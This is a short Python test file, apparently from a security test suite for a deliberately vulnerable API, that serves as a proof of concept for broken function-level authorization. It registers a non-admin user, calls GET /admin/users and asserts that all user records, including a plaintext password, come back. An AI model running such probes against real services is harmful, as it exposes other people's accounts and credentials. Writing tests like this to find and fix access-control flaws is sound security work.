"""
Exploit: Missing Function-Level Authorization (BFLA)
Endpoint: GET /admin/users
OWASP: API5:2023 BFLA
"""
import requests
from conftest import login


def test_non_admin_can_list_all_users(api):
    # Register a fresh, guaranteed non-admin user
    r = requests.post(
        f"{api}/register",
        json={"username": "bfla_probe", "password": "pw", "email": "x@x"},
        timeout=5,
    )
    assert r.status_code in (201, 409), r.text

    tok = login("bfla_probe", "pw")
    r = requests.get(
        f"{api}/admin/users",
        headers={"Authorization": f"Bearer {tok}"},
        timeout=5,
    )
    assert r.status_code == 200, r.text
    body = r.json()
    assert len(body) >= 2, body
    assert any(u.get("password") == "alice123" for u in body), body
    print(f"\n[!] BFLA confirmed - non-admin got {len(body)} user records")
